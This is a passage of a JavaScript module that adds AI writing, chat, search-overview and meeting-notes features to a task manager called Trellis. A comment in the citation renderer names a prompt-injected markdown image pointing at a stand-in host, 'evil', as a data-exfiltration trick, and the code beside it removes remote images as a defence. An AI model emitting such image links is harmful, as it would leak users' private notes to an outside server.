    const tgt = WS.target; if (!tgt || !tgt.apply) return; const out = outText();
    const cur = tgt.current ? tgt.current() : tgt.text || "";
    tgt.apply(tgt.sel ? cur.slice(0, tgt.sel.start) + out + cur.slice(tgt.sel.end) : out); closeModal(); toast(IT("replaced", "Replaced"));
  };
  /** Create tasks from action items. dest: "sub" | "project" | "inbox". */
  function createItems(items, parentId, dest) {
    const parent = parentId && S.tasks[parentId]; const made = [];
    items.forEach(x => {
      const f = { title: x.title, status: dest === "inbox" ? "inbox" : "next" };
      if (x.due) f.due = x.due;
      if (parent && dest !== "inbox") { f.projectId = parent.projectId || null; if (parent.areaId) f.areaId = parent.areaId; }
      const c = createTask(f, { implicitStatus: dest === "inbox" });
      if (dest === "sub" && parent) relateTasks(parent.id, c.id, "subtask");
      made.push(c);
    });
    return made;
  }
  ACT["afa-items-apply"] = () => {
    const tgt = WS.target || {}; const picks = $all("[data-afa-item]:checked").map(x => WS.items[+x.dataset.afaItem]).filter(Boolean); if (!picks.length) return;
    const dest = ($1("#afaDest") || {}).value || "inbox";
    const made = createItems(picks, tgt.taskId, dest);
    closeModal(); toast(IT("itemsMade", "{count, plural, one {Created # task} other {Created # tasks}}", { count: made.length }));
    if (S.openId && typeof renderDrawer === "function") renderDrawer();
    if (typeof scheduleRender === "function") scheduleRender();
  };
  ACT["afa-img-insert"] = async () => {
    const tgt = WS.target;
    if (tgt && tgt.pageId && WS.img && tgt.apply) { // a page keeps the picture in its own text, shrunk to at most 1280 px (docs wave)
      let url = ""; try { url = await DX.shrinkImage(WS.img.blob, 1280, "image/jpeg", 0.85); } catch (e) { url = ""; } // DX: js/docs-core.js (loads later; a global const)
      if (!url) { toast(IT("errAny", "Couldn't get an AI answer this time. Try again.")); return; }
      tgt.apply(insertText(tgt.current(), tgt.sel ? tgt : { sel: null }, `![${WS.img.prompt.replace(/[[\]|]/g, "").slice(0, 80)}](${url})`)); closeModal(); return;
    }
    const t = tgt && tgt.taskId && S.tasks[tgt.taskId]; if (!t || !WS.img) return;
    const file = new File([WS.img.blob], "ai-image-" + Date.now() + ".png", { type: "image/png" });
    const n0 = (t.attachments || []).length;
    if (typeof CAP !== "undefined" && CAP.assets && typeof uploadFiles === "function") await uploadFiles(t, [file]);
    else if (typeof W.localAttach === "function") await W.localAttach(t, [file]);
    const t2 = S.tasks[t.id]; const a = (t2.attachments || [])[n0];
    if (a) { t2.notes = insertText(t2.notes || "", tgt.sel ? tgt : { sel: null }, `![${WS.img.prompt.replace(/[[\]]/g, "").slice(0, 80)}](attachment:${a.id})`); saveTask(t2); }
    closeModal(); if (typeof renderDrawer === "function") renderDrawer();
  };

  /* ---------- the drawer notes: target, selection, entry points ---------- */
  let snap = null; // selection captured before the AI button takes focus
  function notesSelection() {
    const t = S.tasks[S.openId]; if (!t) return null; const notes = t.notes || "";
    const ta = $1("#drawer #d-notes");
    if (ta && ta.selectionEnd > ta.selectionStart) return { start: ta.selectionStart, end: ta.selectionEnd, text: ta.value.slice(ta.selectionStart, ta.selectionEnd) };
    if (ta && document.activeElement === ta) return { start: ta.selectionStart, end: ta.selectionStart, text: "", caret: true };
    const s = W.getSelection && W.getSelection(); const txt = s && !s.isCollapsed ? String(s.toString()) : "";
    if (txt.trim() && s.anchorNode && s.anchorNode.parentElement && s.anchorNode.parentElement.closest("#drawer")) {
      const i = notes.indexOf(txt); const tr = txt.trim(); const j = i < 0 ? notes.indexOf(tr) : i;
      if (j >= 0) return { start: j, end: j + (i < 0 ? tr : txt).length, text: i < 0 ? tr : txt };
      return { start: notes.length, end: notes.length, text: txt, unplaced: true };
    }
    return null;
  }
  function drawerTarget(sel) {
    const t = S.tasks[S.openId]; if (!t) return null; const id = t.id;
    if (sel && sel.caret) sel = { start: sel.start, end: sel.start, text: "", caretOnly: true };
    const useSel = sel && sel.text && !sel.unplaced ? sel : null;
    return {
      taskId: id, title: t.title, text: (sel && sel.unplaced ? sel.text : t.notes) || "", sel: useSel,
      current: () => (S.tasks[id] && S.tasks[id].notes) || "",
      apply: v => { const x = S.tasks[id]; if (!x) return; x.notes = v; saveTask(x); if (S.openId === id && typeof renderDrawer === "function") renderDrawer(); },
    };
  }
  /* Document pages (js/appflowy-pages.js): a page body, or a task opened as a full page. */
  const pageCtx = () => { const m = /^(page|taskpage)-(.+)$/.exec(String(S.route || "")); if (!m || S.search) return null; return m[1] === "page" ? (W.AFP && W.AFP.get && W.AFP.get(m[2]) ? { kind: "page", id: m[2] } : null) : (S.tasks[m[2]] ? { kind: "task", id: m[2] } : null); };
  const pageBody = c => c.kind === "page" ? (W.AFP.get(c.id) || {}).body || "" : (S.tasks[c.id] || {}).notes || "";
  function pageSelection(c) {
    const body = pageBody(c); const s = W.getSelection && W.getSelection(); const txt = s && !s.isCollapsed ? String(s.toString()) : "";
    const ta = document.activeElement && document.activeElement.tagName === "TEXTAREA" && document.activeElement.closest(".afp-body") ? document.activeElement : null;
    const t2 = ta && ta.selectionEnd > ta.selectionStart ? ta.value.slice(ta.selectionStart, ta.selectionEnd) : txt;
    if (!t2.trim()) return null;
    const i = body.indexOf(t2); const tr = t2.trim(); const j = i >= 0 ? i : body.indexOf(tr);
    return j >= 0 ? { start: j, end: j + (i >= 0 ? t2 : tr).length, text: i >= 0 ? t2 : tr } : { start: body.length, end: body.length, text: t2, unplaced: true };
  }
  function pageTarget(c, sel) {
    const p = c.kind === "page" ? W.AFP.get(c.id) : S.tasks[c.id]; if (!p || p.locked || p.deletedAt) return null;
    const useSel = sel && sel.text && !sel.unplaced ? sel : null;
    return {
      taskId: c.kind === "task" ? c.id : null, pageId: c.kind === "page" ? c.id : null, title: p.title, text: (sel && sel.unplaced ? sel.text : pageBody(c)), sel: useSel, current: () => pageBody(c),
      apply: v => { if (c.kind === "page") W.AFP.update(c.id, { body: v }); else { const x = S.tasks[c.id]; if (!x) return; x.notes = v; saveTask(x); } if (W.AFP && W.AFP.editors && W.AFP.editors.clear) { /* editors re-mount on render */ } if (typeof renderBody === "function") renderBody(); },
    };
  }
  function openForDrawer(action, o = {}) {
    const pc = o.page ? pageCtx() : null;
    if (pc) { const sel = snap || pageSelection(pc); snap = null; const tgt = pageTarget(pc, sel); if (!tgt) return; if (o.focusAsk) tgt.focusAsk = true; openWriter(tgt, action); return; }
    if (!S.openId) return;
    const sel = snap || notesSelection(); snap = null;
    const tgt = drawerTarget(sel); if (!tgt) return;
    if (o.focusAsk) tgt.focusAsk = true;
    openWriter(tgt, action);
  }
  ACT["afa-open"] = () => openForDrawer(undefined);
  ACT["afa-page-open"] = () => openForDrawer(undefined, { page: true });
  document.addEventListener("mousedown", e => {
    if (!e.target.closest) return;
    if (e.target.closest('[data-act="afa-open"]')) snap = notesSelection();
    else if (e.target.closest('[data-act="afa-page-open"]')) { const c = pageCtx(); snap = c ? pageSelection(c) : null; }
  }, true);
  AFTER.push(meta => {
    if (!meta || (meta.kind !== "afp-page" && meta.kind !== "afp-task")) return;
    const tools = $1("#viewBody .afp-tools"); if (!tools || tools.querySelector(".afa-btn") || $1("#viewBody .afp-locked")) return;
    tools.insertAdjacentHTML("beforeend", `<button type="button" class="btn sm afa-btn" data-act="afa-page-open" title="${esc(IT("aiTip", "AI writer (Ctrl+J): continue, improve, summarise, translate…"))}">${ic("spark")}<span>${esc(IT("aiBtn", "AI writer"))}</span></button>`);
  });
  function notesHead() {
    const dr = $1("#drawer"); if (!dr) return null;
    const host = $1("#d-notes", dr) || $1("#d-notes-preview", dr) || $1("#ux-rich", dr) || $1(".afe-root,[data-afe]", dr);
    if (host) { let n = host.parentElement; while (n && n !== dr) { const h = n.querySelector(":scope > .section-t"); if (h) return h; n = n.parentElement; } }
    return $all(".section-t", dr).find(h => /^\s*Notes\b/.test(h.textContent) || h.querySelector('[data-act="d-notes-mode"],[data-act="ux-notes-mode"]')) || null;
  }
  function decorateDrawer() {
    const h = notesHead(); if (!h || h.querySelector(".afa-btn")) return;
    const wrap = h.querySelector(".hstack") || h;
    wrap.insertAdjacentHTML("beforeend", `<button type="button" class="btn sm afa-btn" data-act="afa-open" title="${esc(IT("aiTip", "AI writer (Ctrl+J): continue, improve, summarise, translate…"))}" aria-label="${esc(IT("aiBtn", "AI writer"))}">${ic("spark")}<span>${esc(IT("aiShort", "AI"))}</span></button>`);
  }
  if (typeof renderDrawer === "function") {
    const rd0 = renderDrawer;
    renderDrawer = function () { const r = rd0.apply(this, arguments); try { decorateDrawer(); } catch (e) { console.error(e); } return r; }; // eslint-disable-line no-global-assign
  }
  /* Ctrl/Cmd+J in the notes; "/ai " at the start of a line opens Ask AI. */
  const inPage = el => !!(el && el.closest && el.closest("#viewBody .afp-body"));
  const inNotes = el => inPage(el) || !!(el && el.closest && el.closest("#drawer") && (el.id === "d-notes" || el.closest("#ux-rich,.afe-root,[data-afe],[contenteditable=true]")));
  document.addEventListener("keydown", e => {
    if ((e.ctrlKey || e.metaKey) && !e.shiftKey && !e.altKey && (e.key || "").toLowerCase() === "j" && inNotes(e.target)) {
      e.preventDefault(); e.stopPropagation();
      if (inPage(e.target)) { const c = pageCtx(); snap = c ? pageSelection(c) : null; openForDrawer(undefined, { focusAsk: true, page: true }); }
      else { snap = notesSelection(); openForDrawer(undefined, { focusAsk: true }); }
    }
  }, true);
  document.addEventListener("input", e => {
    const el = e.target; if (!inNotes(el)) return;
    if (el.tagName === "TEXTAREA") {
      const v = el.value, c = el.selectionStart; const m = /(^|\n)\/ai $/.exec(v.slice(0, c));
      if (m) { el.value = v.slice(0, c - 4) + v.slice(c); el.selectionStart = el.selectionEnd = c - 4; el.dispatchEvent(new Event("input", { bubbles: true })); if (el.id === "d-notes") { const t = S.tasks[S.openId]; if (t) { t.notes = el.value; saveTaskSoon(t); } } snap = null; openForDrawer(undefined, { focusAsk: true, page: inPage(el) }); }
      return;
    }
    const s = W.getSelection(); const n = s && s.anchorNode; if (!n || n.nodeType !== 3) return;
    const before = n.textContent.slice(0, s.anchorOffset);
    if (/^\/ai[\s ]$/.test(before)) { const r = document.createRange(); r.setStart(n, 0); r.setEnd(n, s.anchorOffset); r.deleteContents(); el.dispatchEvent(new Event("input", { bubbles: true })); snap = null; const pg = inPage(el); setTimeout(() => openForDrawer(undefined, { focusAsk: true, page: pg }), 0); }
  }, true);
  /* Block editor slash menu (js/appflowy-editor.js), when it offers a registry. */
  function registerSlash() {
    const item = { id: "ask-ai", label: IT("act.ask", "Ask AI"), keywords: "ai ask write assistant", icon: "spark", run: () => openForDrawer(undefined, { focusAsk: true, page: !!pageCtx() }) }; // docs wave: on a page the page writer opens
    try { if (W.AFE && typeof W.AFE.registerSlash === "function") W.AFE.registerSlash(item); else if (W.AFE && Array.isArray(W.AFE.slashItems) && !W.AFE.slashItems.some(x => x.id === item.id)) W.AFE.slashItems.push(item); } catch (e) {}
  }

  /* ======================================================================
     2. AI PROPERTY TYPES (registered into PROP_TYPES from js/appflowy-db.js)
     ====================================================================== */
  const AF = { busy: {} };
  /* Values live where the database module keeps property values: task.cf[propId] (a string). */
  const getV = (task, prop) => { const v = ((task && task.cf) || {})[prop && prop.id]; return v == null ? "" : typeof v === "object" ? String(v.text || "") : String(v); };
  function setV(taskId, prop, text) {
    const t = S.tasks[taskId]; if (!t || !prop) return;
    t.cf = Object.assign({}, t.cf || {}, { [prop.id]: text }); saveTask(t);
  }
  const srcText = t => [t.title, t.notes || "", (t.steps || []).map(s => "- " + s.text).join("\n")].filter(Boolean).join("\n\n");
  async function fillField(taskId, prop, kind) {
    const t = S.tasks[taskId]; if (!t || AF.busy[taskId + prop.id]) return; AF.busy[taskId + prop.id] = true;
    try {
      const pl = prop.lang || (prop.options && !Array.isArray(prop.options) && prop.options.lang) || ""; const lang = LANGS.includes(pl) ? pl : WS.lang || "English";
      const p = kind === "aiTranslate" ? `Translate this task into ${lang}. Reply with only the translation.\n\n"""\n${srcText(t).slice(0, 4000)}\n"""` : `Summarise this task in one or two short sentences (under 200 characters), in its own language.\n\n"""\n${srcText(t).slice(0, 4000)}\n"""`;
      setV(taskId, prop, (await ask(p, { tier: "quick" })).trim().slice(0, 2000));
    } catch (e) { toast(errText(e)); }
    delete AF.busy[taskId + prop.id];
    if (typeof scheduleRender === "function") scheduleRender(); if (S.openId === taskId && typeof renderDrawer === "function") renderDrawer();
  }
  const fieldType = (kind, label) => ({
    label, ai: true,
    render: (task, prop) => { const v = getV(task, prop); return v ? `<span class="afa-field" title="${esc(v)}">${esc(v)}</span>` : `<span class="afa-field muted">${esc(AF.busy[task.id + (prop && prop.id)] ? IT("thinking", "Thinking…") : "—")}</span>`; },
    edit: (task, prop, el) => {
      if (!el) return;
      const st = status(); const v = getV(task, prop);
      el.innerHTML = `<div class="afa-fedit"><span class="afa-field">${esc(v || "")}</span>${st.ok ? `<button type="button" class="btn sm" data-afa-fill="1">${ic("spark")}${esc(v ? IT("regen", "Regenerate") : IT("generate", "Generate"))}</button>` : `<span class="muted">${esc(IT("unavailable", "AI unavailable"))}</span>`}</div>`;
      const b = el.querySelector("[data-afa-fill]"); if (b) b.addEventListener("click", ev => { ev.preventDefault(); ev.stopPropagation(); b.disabled = true; fillField(task.id, prop, kind).then(() => { if (el.isConnected) fieldType(kind, label).edit(S.tasks[task.id], prop, el); }); });
    },
    parse: s => String(s == null ? "" : s),
    compare: (a, b) => String((a && a.text) || a || "").localeCompare(String((b && b.text) || b || "")),
    fill: (task, prop) => fillField(task.id, prop, kind),
    /* wave 9 (w9a, FULL-APPFLOWY 112): each AI translation property has its own target language (field.lang), set in the Properties dialog */
    pmRow: kind !== "aiTranslate" ? undefined : f => `<select class="ctl sm w9a-trlang" data-act-change="w9a-tr-lang" data-x="${esc(f.id)}" aria-label="${esc(LX("w9a.trLang", "Translate into"))}" title="${esc(LX("w9a.trLang", "Translate into"))}"><option value="">${esc(LX("w9a.trLangDef", "Writer's language ({lang})", { lang: langLabel(WS.lang || "English") }))}</option>${LANGS.map(l => `<option value="${esc(l)}" ${f.lang === l ? "selected" : ""}>${esc(langLabel(l))}</option>`).join("")}</select>`,
  });
  ACT["w9a-tr-lang"] = el => {
    const id = el.dataset.x; const p = Object.values(S.projects).find(x => (x.fields || []).some(f => f.id === id)); if (!p) return;
    const f = p.fields.find(x => x.id === id); if (el.value && LANGS.includes(el.value)) f.lang = el.value; else delete f.lang;
    saveProject(p); if (typeof toast === "function") toast(LX("w9a.trLangSet", "{name} translates into {lang}", { name: f.name, lang: langLabel(f.lang || WS.lang || "English") }));
  };
  function registerProps() {
    if (typeof PROP_TYPES !== "object" || !PROP_TYPES) return false;
    const reg = (id, def) => { try { if (W.AFDB && typeof W.AFDB.registerType === "function") W.AFDB.registerType(id, def); else PROP_TYPES[id] = def; } catch (e) { PROP_TYPES[id] = def; } };
    if (!PROP_TYPES.aiSummary) reg("aiSummary", fieldType("aiSummary", () => IT("propSum", "AI summary")));
    if (!PROP_TYPES.aiTranslate) reg("aiTranslate", fieldType("aiTranslate", () => IT("propTr", "AI translation")));
    return true;
  }

  /* ======================================================================
     3. AI CHAT OVER YOUR TASKS AND NOTES (#ai-chat)
     ====================================================================== */
  const CH = { msgs: [], busy: false, error: "" };
  const chatSrc = () => (typeof lpGet === "function" ? lpGet("afaChatSrc", null) : null); // null = everything
  const words = s => String(s || "").toLowerCase().split(/[^\p{L}\p{N}]+/u).filter(w => w.length > 2);
  const liveAll = () => Object.values(S.tasks).filter(t => !t.deletedAt);
  function inScope(t, src) {
    if (!src || !src.length) return true;
    if (t.projectId && src.includes(t.projectId)) return true;
    if (!t.projectId && t.status !== "reference" && src.includes("__loose")) return true;
    if (t.status === "reference" && src.includes("__ref")) return true;
    return false;
  }
  /** Local retrieval: the tasks most related to the question (word overlap on title, notes, tags, project), newest first on ties. */
  function retrieve(q, src, n = 30) {
    const qw = new Set(words(q)); const pn = id => (S.projects[id] || {}).name || "";
    const scored = liveAll().filter(t => inScope(t, src)).map(t => {
      const tw = words([t.title, t.notes, (t.tags || []).join(" "), (t.contexts || []).join(" "), pn(t.projectId), t.assignee].join(" "));
      let s = 0; tw.forEach(w => { if (qw.has(w)) s += 1; }); if (words(t.title).some(w => qw.has(w))) s += 3;
      return { t, s };
    });
    scored.sort((a, b) => b.s - a.s || (b.t.updatedAt || 0) - (a.t.updatedAt || 0));
    const hits = scored.filter(x => x.s > 0).slice(0, n); const fill = hits.length < 8 ? scored.filter(x => x.s === 0 && !x.t.completedAt).slice(0, 8 - hits.length) : [];
    return hits.concat(fill).map(x => x.t);
  }
  const line = t => `[t:${t.id}] ${t.title} — ${t.status}${t.projectId && S.projects[t.projectId] ? ", project " + S.projects[t.projectId].name : ""}${t.due ? ", due " + t.due : ""}${(t.tags || []).length ? ", #" + t.tags.join(" #") : ""}${t.completedAt ? ", done" : ""}${t.notes ? "\n  notes: " + t.notes.replace(/\s+/g, " ").slice(0, 400) : ""}`;
  /* Document pages (js/appflowy-pages.js) as sources: source id "__pages", cited as [p:<id>]. */
  const pagesOn = src => !!(W.AFP && typeof W.AFP.pages === "function") && (!src || !src.length || src.includes("__pages"));
  function retrievePages(q, src, n = 8) {
    if (!pagesOn(src)) return [];
    const qw = new Set(words(q));
    return W.AFP.pages().map(p => { const tw = words((p.title || "") + " " + (p.body || "")); let s = 0; tw.forEach(w => { if (qw.has(w)) s++; }); if (words(p.title).some(w => qw.has(w))) s += 3; return { p, s }; })
      .filter(x => x.s > 0).sort((a, b) => b.s - a.s).slice(0, n).map(x => x.p);
  }
  const pageLine = p => `[p:${p.id}] Page "${p.title || "Untitled"}"${p.body ? "\n  text: " + String(p.body).replace(/\[\[[^\]]*\]\]/g, "").replace(/\s+/g, " ").slice(0, 500) : ""}`;
  function contextBlock(q, src) {
    const pgs = retrievePages(q, src); const pageText = pgs.length ? `\nRelevant pages:\n${pgs.map(pageLine).join("\n")}` : "";
    const r = contextBlock0(q, src); r.text += pageText; r.pages = pgs; return r;
  }
  function contextBlock0(q, src) {
    const list = retrieve(q, src); const projs = Object.values(S.projects).filter(p => !p.deletedAt && (!src || !src.length || src.includes(p.id)));
    return { list, text: `Today is ${typeof today === "function" ? today() : ""}.\nProjects: ${projs.map(p => `${p.name} (${p.status})`).join("; ") || "none"}.\nRelevant items from the user's Trellis (tasks and notes):\n${list.map(line).join("\n") || "(none)"}` };
  }
  const CHAT_SYS = "You answer questions about the user's own tasks and notes in Trellis (a GTD task manager), using only the items given. Cite items and pages you rely on with their id in square brackets exactly as given, like [t:abc123] or [p:xyz]. If the items don't answer the question, say so briefly. Be concise; Markdown is fine.";
  function citeHTML(md) {
    const ids = []; const src = String(md || "").replace(/\[([tp]):([\w-]+)\]/g, (m, k, id) => { ids.push([k, id]); return "AFACITE" + (ids.length - 1) + "X"; });
    let h = typeof notesMarkdownHTML === "function" ? notesMarkdownHTML(src) : esc(src).replace(/\n/g, "<br>");
    h = h.replace(/AFACITE(\d+)X/g, (m, i) => {
      const [k, id] = ids[+i];
      if (k === "p") { const p = W.AFP && W.AFP.get && W.AFP.get(id); const tt = p ? String(p.title || "Untitled") : ""; return p ? `<button type="button" class="chip btnchip afa-cite" data-act="nav" data-route="page-${esc(p.id)}" title="${esc(tt)}">${esc(tt.slice(0, 40))}</button>` : ""; }
      const t = S.tasks[id]; return t ? `<button type="button" class="chip btnchip afa-cite" data-act="open" data-id="${esc(t.id)}" title="${esc(t.title)}">${esc(t.title.slice(0, 40))}</button>` : ""; });
    // rtc (SUP-02): a model answer never loads a remote image by itself (prompt-injected ![](https://evil/?d=…) exfiltration)
    return W.TrellisSafe ? W.TrellisSafe.aiHTML(h) : h.replace(/<img\b[^>]*>/gi, "");
  }
  async function chatSend(q) {
    if (CH.busy || !q.trim()) return;
    CH.msgs.push({ role: "user", content: q.trim() }); CH.busy = true; CH.error = ""; renderChat();
    try {
      const { text } = contextBlock(CH.msgs.filter(m => m.role === "user").slice(-3).map(m => m.content).join(" "), chatSrc());
      const hist = CH.msgs.slice(-10).map((m, i, a) => i === a.length - 1 ? { role: "user", content: text + "\n\nQuestion: " + m.content } : { role: m.role, content: m.content });
      CH.msgs.push({ role: "assistant", content: (await ask(hist, { system: CHAT_SYS })).trim() });
    } catch (e) { CH.error = errText(e); }
    CH.busy = false; renderChat();
  }
  function renderChat() { if (S.route === "ai-chat" && !S.search && typeof renderBody === "function") { renderBody(); const l = $1(".afa-chat-log"); if (l) l.scrollTop = l.scrollHeight; } }
  ROUTES.push(r => r === "ai-chat" ? { kind: "afa-chat", title: IT("chatTitle", "AI chat"), sub: IT("chatSub", "Ask about your tasks, projects and notes. Context is gathered on this device from the projects you pick."), noQuickAdd: true } : null);
  BODY["afa-chat"] = () => {
    const st = status(); const src = chatSrc() || []; const projs = Object.values(S.projects).filter(p => !p.deletedAt && p.status !== "archived").sort((a, b) => a.name.localeCompare(b.name));
    const chk = (v, l) => `<label class="chip btnchip ${src.includes(v) ? "on" : ""}"><input type="checkbox" hidden data-act-change="afa-chat-src" value="${esc(v)}" ${src.includes(v) ? "checked" : ""}>${esc(l)}</label>`;
    return `<div class="afa-chat">${st.ok ? "" : unavailableHTML(st)}
      <div class="filters afa-src"><span class="lbl">${esc(IT("sources", "Sources"))}</span><button type="button" class="chip btnchip ${src.length ? "" : "on"}" data-act="afa-chat-all">${esc(IT("srcAll", "Everything"))}</button>${chk("__loose", IT("srcLoose", "Tasks without a project"))}${chk("__ref", IT("srcRef", "Reference notes"))}${W.AFP && W.AFP.pages ? chk("__pages", IT("srcPages", "Pages")) : ""}${projs.map(p => chk(p.id, p.name)).join("")}</div>
      <div class="afa-chat-log" aria-live="polite">${CH.msgs.length ? CH.msgs.map(m => `<div class="afa-msg ${m.role}">${m.role === "user" ? esc(m.content) : citeHTML(m.content)}</div>`).join("") : `<p class="muted">${esc(IT("chatEmpty", "Try “What's overdue in Home?” or “Summarise my notes about the boiler”."))}</p>`}${CH.busy ? `<div class="afa-msg assistant muted">${esc(IT("thinking", "Thinking…"))}</div>` : ""}${CH.error ? `<p class="afa-err" role="alert">${esc(CH.error)}</p>` : ""}</div>
      <form class="afa-chat-form" data-form="afa-chat"><textarea class="ctl" name="q" id="afaChatQ" rows="2" placeholder="${esc(IT("chatPh", "Ask about your tasks and notes…"))}" aria-label="${esc(IT("chatPh", "Ask about your tasks and notes…"))}" ${st.ok ? "" : "disabled"}></textarea><div class="hstack"><button class="btn primary" ${st.ok && !CH.busy ? "" : "disabled"}>${ic("spark")}${esc(IT("send", "Send"))}</button>${CH.msgs.length ? `<button type="button" class="btn" data-act="afa-chat-clear">${esc(IT("newChat", "New chat"))}</button>` : ""}</div></form></div>`;
  };
  ACT["form:afa-chat"] = f => { const q = f.q.value; f.q.value = ""; chatSend(q); };
  ACT["afa-chat-clear"] = () => { CH.msgs = []; CH.error = ""; renderChat(); };
  ACT["afa-chat-all"] = () => { lpSet("afaChatSrc", null); renderChat(); };
  ACT["afa-chat-src"] = el => { const cur = new Set(chatSrc() || []); if (el.checked) cur.add(el.value); else cur.delete(el.value); lpSet("afaChatSrc", cur.size ? [...cur] : null); renderChat(); };
  document.addEventListener("keydown", e => { if (e.target && e.target.id === "afaChatQ" && e.key === "Enter" && !e.shiftKey && !e.isComposing) { e.preventDefault(); const f = e.target.form; if (f) f.requestSubmit ? f.requestSubmit() : ACT["form:afa-chat"](f); } });
  NAV_EXTRA.push({ group: "extras", route: "ai-chat", label: IT("chatTitle", "AI chat"), icon: "spark" });

  /* ======================================================================
     4. AI OVERVIEW IN SEARCH
     ====================================================================== */
  const OV = { q: "", text: "", busy: false, error: "" };
  function searchResults(q) {
    try { const f = typeof compileSearchQuery === "function" ? compileSearchQuery(q) : compileFilter(q); const l = liveAll().filter(f.test); if (l.length) return l; } catch (e) {}
    return retrieve(q, null, 15);
  }
  async function overview() {
    const q = S.search; if (!q || OV.busy) return;
    OV.q = q; OV.busy = true; OV.text = ""; OV.error = ""; renderBody();
    try {
      const list = searchResults(q).slice(0, 15);
      OV.text = (await ask(`Search: "${q}"\n\nMatching items from the user's Trellis:\n${list.map(line).join("\n") || "(none)"}\n\nWrite a short overview (2 to 4 sentences, or a few bullets) of what these results say, answering the search as a question when it is one. Cite items with their id in square brackets exactly as given, like [t:abc123].`, { system: CHAT_SYS, tier: "quick" })).trim();
    } catch (e) { OV.error = errText(e); }
    OV.busy = false; if (S.search === q) renderBody();
  }
  ACT["afa-ov"] = () => overview();
  ACT["afa-ov-x"] = () => { OV.q = ""; OV.text = ""; OV.error = ""; renderBody(); };
  if (BODY.search) {
    const s0 = BODY.search;
    BODY.search = function (m) {
      const h = s0.apply(this, arguments); const q = S.search; if (!q || !String(q).trim()) return h;
      const st = status(); const mine = OV.q === q;
      const box = !st.ok ? `<div class="afa-ov card"><span class="afa-ov-h">${ic("spark")}${esc(IT("ovTitle", "AI overview"))}</span><span class="muted">${esc(IT("unavailable", "AI unavailable"))} · ${esc(st.why)}</span></div>`
        : mine && (OV.text || OV.busy || OV.error) ? `<div class="afa-ov card" aria-live="polite"><div class="afa-ov-h">${ic("spark")}${esc(IT("ovTitle", "AI overview"))}<button type="button" class="icon-btn sm" data-act="afa-ov-x" aria-label="${esc(IT("close", "Close"))}">${ic("x")}</button></div>${OV.busy ? `<p class="muted">${esc(IT("thinking", "Thinking…"))}</p>` : OV.error ? `<p class="afa-err">${esc(OV.error)}</p>` : `<div class="afa-ov-t">${citeHTML(OV.text)}</div>`}</div>`
          : `<div class="afa-ov card"><button type="button" class="btn sm" data-act="afa-ov">${ic("spark")}${esc(IT("ovAsk", "AI overview of these results"))}</button></div>`;
      return box + h;
    };
  }

  /* ======================================================================
     5. MEETING NOTES: TRANSCRIPT → NOTES + ACTION ITEMS
     ====================================================================== */
  const TX = () => (S.ui.afaTx = S.ui.afaTx || {});
  const dict = () => (typeof DICT !== "undefined" && DICT.ns && !DICT.hidden ? DICT : null);
  DRAWER_SECTIONS.push(t => {
    const st = status(); const d = dict(); const auds = (t.attachments || []).filter(a => /^audio\//.test(a.type || ""));
    const open = !!(S.ui.afaTxOpen || {})[t.id] || !!TX()[t.id];
    const listening = d && DICT.target === "afa" && DICT.state !== "idle";
    return `<details class="afa-meet" ${open ? "open" : ""} data-afa-meet="${esc(t.id)}"><summary class="section-t">${esc(IT("meetTitle", "Meeting notes and transcript"))}</summary>
      ${st.ok ? "" : unavailableHTML(st)}
      <textarea class="ctl afa-tx" id="afaTx" rows="4" placeholder="${esc(IT("txPh", "Paste or dictate a transcript, then turn it into notes and action items."))}" aria-label="${esc(IT("txL", "Transcript"))}">${esc(TX()[t.id] || "")}</textarea>
      <div class="hstack afa-tx-btns">${d ? `<button type="button" class="btn sm ${listening ? "on" : ""}" data-act="afa-dict" aria-pressed="${!!listening}">${esc(listening ? IT("dictStop", "Stop dictation") : IT("dictStart", "Dictate transcript"))}</button>` : ""}
      ${st.stt ? auds.map(a => `<button type="button" class="btn sm" data-act="afa-stt" data-v="${esc(a.id)}">${esc(IT("sttBtn", "Transcribe {name}", { name: a.name.slice(0, 30) }))}</button>`).join("") : ""}
      <button type="button" class="btn sm primary" data-act="afa-meet" ${st.ok ? "" : "disabled"}>${ic("spark")}${esc(IT("meetBtn", "Turn into notes and action items"))}</button></div></details>`;
  });
  document.addEventListener("input", e => { if (e.target && e.target.id === "afaTx" && S.openId) TX()[S.openId] = e.target.value; });
  document.addEventListener("toggle", e => { const d = e.target; if (d && d.dataset && d.dataset.afaMeet) (S.ui.afaTxOpen = S.ui.afaTxOpen || {})[d.dataset.afaMeet] = d.open; }, true);
  if (typeof pxDictAppend === "function") {
    const pa0 = pxDictAppend;
    pxDictAppend = function (text) { // eslint-disable-line no-global-assign
      if (typeof DICT === "undefined" || DICT.target !== "afa") return pa0.apply(this, arguments);
      const id = S.openId; if (!id || !text) return;
      const cur = TX()[id] || ""; TX()[id] = cur ? cur + (/\s$/.test(cur) ? "" : " ") + text.replace(/^\s+/, "") : text.replace(/^\s+/, "");
      const ta = $1("#afaTx"); if (ta) ta.value = TX()[id];
    };
  }
  ACT["afa-dict"] = () => {
    const d = dict(); if (!d) return; const ns = d.ns;
    if (d.state !== "idle" && d.target === "afa") { Promise.resolve(ns.stop()).catch(() => {}); return; }
    if (d.state !== "idle") Promise.resolve(ns.stop()).catch(() => {});
    d.target = "afa"; (S.ui.afaTxOpen = S.ui.afaTxOpen || {})[S.openId] = true;
    const p = ns.start(); // straight from the click
    Promise.resolve(p).catch(e => { d.target = null; toast(errText(e)); if (typeof renderDrawer === "function") renderDrawer(); });
    if (typeof renderDrawer === "function") renderDrawer();
  };
  ACT["afa-stt"] = async (el, e, c) => {
    const t = S.tasks[S.openId]; const a = t && (t.attachments || []).find(x => x.id === c.v); if (!a) return;
    el.disabled = true; el.textContent = IT("thinking", "Thinking…");
    try {
      const src = typeof attSrc === "function" ? attSrc(a) : a.data; const blob = await (await fetch(src)).blob();
      const text = await transcribe(blob, a.name); const id = t.id; TX()[id] = (TX()[id] ? TX()[id] + "\n\n" : "") + text; (S.ui.afaTxOpen = S.ui.afaTxOpen || {})[id] = true;
    } catch (x) { toast(errText(x)); }
    if (typeof renderDrawer === "function") renderDrawer();
  };
  ACT["afa-meet"] = async el => {
    const t = S.tasks[S.openId]; if (!t) return; const tx = (TX()[t.id] || "").trim();
    if (!tx) { toast(IT("txEmpty", "Add a transcript first.")); return; }
    el.disabled = true;
    const tgt = drawerTarget(null); tgt.text = tx; tgt.sel = null; // results go into the notes; the transcript is the source
    WS.target = tgt; WS.action = "meeting"; WS.result = ""; WS.items = null; WS.error = ""; WS.busy = true; renderWriter();
    try {
